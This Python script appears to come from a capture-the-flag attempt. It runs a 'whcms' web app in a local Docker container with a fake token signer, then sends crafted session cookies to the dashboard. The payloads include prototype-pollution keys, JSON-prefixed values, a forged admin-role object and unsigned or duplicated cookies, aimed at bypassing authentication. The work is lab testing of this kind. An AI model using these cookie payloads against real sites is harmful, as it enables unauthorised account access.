#!/usr/bin/env python3
import http.client
import http.server
import json
import shutil
import socket
import socketserver
import subprocess
import threading
import time
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
SRC_RUNTIME = ATTEMPT / "docker_real_login_session_probe"
OUT = ATTEMPT / "real_json_cookie_bypass_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex02-init:latest"
NAME = "whcms-codex07-json-cookie"
WEB_PORT = 37129
SIGNER_PORT = 37130


class ThreadingHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def copy_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "run", "uploads"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
        src = SRC_RUNTIME / sub
        if src.exists():
            for p in src.iterdir():
                if p.is_file():
                    shutil.copy2(p, RUNTIME / sub / p.name)


def start_fake_signer(log):
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_POST(self):
            n = int(self.headers.get("content-length", "0") or "0")
            body = self.rfile.read(n)
            rec = {"path": self.path, "headers": dict(self.headers), "body": body.decode("utf-8", "replace")}
            try:
                rec["json"] = json.loads(body)
            except Exception:
                rec["json"] = None
            log.append(rec)
            data = b'{"token":"FAKE.TOKEN"}'
            self.send_response(200)
            self.send_header("content-type", "application/json")
            self.send_header("content-length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, *_args):
            return

    srv = ThreadingHTTPServer(("127.0.0.1", SIGNER_PORT), Handler)
    th = threading.Thread(target=srv.serve_forever, daemon=True)
    th.start()
    return srv


def start_web():
    run(["docker", "rm", "-f", NAME])
    sh = (
        "set -eu; "
        "gosu whcms /app/bin/whcms-web "
        "> /work/solve/attempt-codex-07/real_json_cookie_bypass_probe/web.stdout "
        "2> /work/solve/attempt-codex-07/real_json_cookie_bypass_probe/web.stderr"
    )
    cmd = [
        "docker", "run", "--name", NAME, "--rm", "--platform", "linux/amd64",
        "--add-host", "host.docker.internal:host-gateway",
        "-p", f"127.0.0.1:{WEB_PORT}:3000",
        "-v", f"{CHAL}:/work",
        "-v", f"{RUNTIME / 'data'}:/app/data",
        "-v", f"{RUNTIME / 'config'}:/app/config",
        "-v", f"{RUNTIME / 'logs'}:/app/logs",
        "-v", f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v", f"{RUNTIME / 'run'}:/run/whcms",
        "-e", f"SIGNER_URL=http://host.docker.internal:{SIGNER_PORT}",
        "--entrypoint", "/bin/bash",
        IMAGE,
        "-lc", sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"))
    deadline = time.time() + 30
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError("web exited early")
        try:
            with socket.create_connection(("127.0.0.1", WEB_PORT), timeout=0.5) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
                if s.recv(64).startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        time.sleep(0.25)
    raise RuntimeError("web not ready")


def get_dashboard(cookie):
    conn = http.client.HTTPConnection("127.0.0.1", WEB_PORT, timeout=8)
    headers = {"Cookie": cookie} if cookie is not None else {}
    conn.request("GET", "/dashboard", headers=headers)
    res = conn.getresponse()
    body = res.read(300).decode("utf-8", "replace")
    out = {"status": res.status, "headers": dict(res.getheaders()), "body": body}
    conn.close()
    return out


def main():
    copy_runtime()
    signer_log = []
    signer = start_fake_signer(signer_log)
    proc = None
    cases = {
        "no_cookie": None,
        "empty_sid": "sid=",
        "raw_proto": "sid=__proto__",
        "raw_constructor": "sid=constructor",
        "raw_object": "sid=[object Object]",
        "json_string_proto": 'sid=j:"__proto__"',
        "json_string_constructor": 'sid=j:"constructor"',
        "json_string_empty": 'sid=j:""',
        "json_array_proto": 'sid=j:["__proto__"]',
        "json_array_constructor": 'sid=j:["constructor"]',
        "json_array_empty": 'sid=j:[""]',
        "json_array_bad": 'sid=j:["bad"]',
        "json_nested_array_proto": 'sid=j:[["__proto__"]]',
        "json_object_admin": 'sid=j:{"username":"whale","role":"admin"}',
        "json_true": "sid=j:true",
        "json_number_zero": "sid=j:0",
        "signed_proto_unsigned": "sid=s:__proto__.bogus",
        "signed_empty_unsigned": "sid=s:.bogus",
        "duplicate_json_then_raw": 'sid=j:["__proto__"]; sid=bad',
        "duplicate_raw_then_json": 'sid=bad; sid=j:["__proto__"]',
    }
    results = []
    try:
        proc = start_web()
        for label, cookie in cases.items():
            before = len(signer_log)
            resp = get_dashboard(cookie)
            results.append({
                "label": label,
                "cookie": cookie,
                "response": resp,
                "new_signer_calls": signer_log[before:],
            })
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()
        signer.shutdown()
    summary = {
        "non_redirect": [
            {"label": r["label"], "status": r["response"]["status"], "location": r["response"]["headers"].get("Location"), "signer_calls": r["new_signer_calls"]}
            for r in results if r["response"]["status"] not in (301, 302, 303)
        ],
        "signer_call_count": len(signer_log),
        "statuses": {r["label"]: [r["response"]["status"], r["response"]["headers"].get("Location"), len(r["new_signer_calls"])] for r in results},
    }
    (OUT / "report.json").write_text(json.dumps({"summary": summary, "results": results}, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
